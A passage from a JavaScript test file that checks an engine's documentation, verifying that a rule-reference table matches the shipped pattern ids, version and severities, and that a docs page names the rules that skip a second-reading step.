    const part = section(page(), "The path a message takes");
    assert.ok(part, 'no "## The path a message takes" heading on the page');
    const from = part.findIndex((line) => /^\s+\d+\. `secondReading\(\)`/.test(line));
    assert.ok(from >= 0, "no numbered step for secondReading() on the page");
    const to = part.findIndex((line, i) => i > from && /^\s*\d+\. /.test(line));
    const step = part.slice(from, to < 0 ? part.length : to).join(" ");
    assert.match(step, /\bskip/, "the secondReading() step doesn't say which rules skip it");
    const unnamed = skipping.filter((id) => !step.includes(`\`${id}\``));
    assert.deepEqual(unnamed, [], "rules marked fromVault that the secondReading() step doesn't name");
  });
}

// ---------- The rule reference ----------
// Keep the rule-by-rule reference complete and version-matched to the shipped pattern table.
{
  require("../load-engine.js")("rules");

  const ROOT = path.join(__dirname, "..", "..");
  const SPEC = path.join(ROOT, "docs", "engine", "rule-reference.md");
  const engine = JSON.parse(fs.readFileSync(path.join(ROOT, "apps", "engine", "package.json"), "utf8"));

  test("every engine rule has a versioned example, limit and severity rationale", () => {
    assert.ok(fs.existsSync(SPEC), "missing docs/engine/rule-reference.md");
    const text = fs.readFileSync(SPEC, "utf8");
    assert.match(text, new RegExp(`^Engine version: ${engine.version.replaceAll(".", "\\.")}\\s*$`, "m"));
    assert.match(text, /^\| Kind \| What it detects \| Example \| Known limits \| Severity \| Why \|$/m);

    const rows = new Map(
      text
        .split(/\r?\n/)
        .filter((line) => /^\| `[^`]+` \|/.test(line))
        .map((line) => {
          const cells = line
            .split("|")
            .slice(1, -1)
            .map((cell) => cell.trim());
          return [cells[0]?.replaceAll("`", ""), cells];
        }),
    );
    assert.deepEqual(
      [...rows.keys()].sort(),
      globalThis.Clotr.PATTERNS.map((rule) => rule.id).sort(),
      "the reference has exactly the built-in rule ids",
    );
    for (const rule of globalThis.Clotr.PATTERNS) {
      const cells = rows.get(rule.id);
      assert.ok(cells, `no rule-reference row for ${rule.id}`);
      assert.equal(cells.length, 6, `${rule.id} must have six documented fields`);
      for (const index of [1, 2, 3, 5]) {
        const field = cells[index];
        assert.ok(
          field.length > 12 && !/\b(?:tbd|todo|n\/a)\b/i.test(field),
          `${rule.id} field ${index} is incomplete`,
        );
      }
      assert.equal(cells[4], rule.severity, `${rule.id} severity must match PATTERNS`);
    }
  });
}
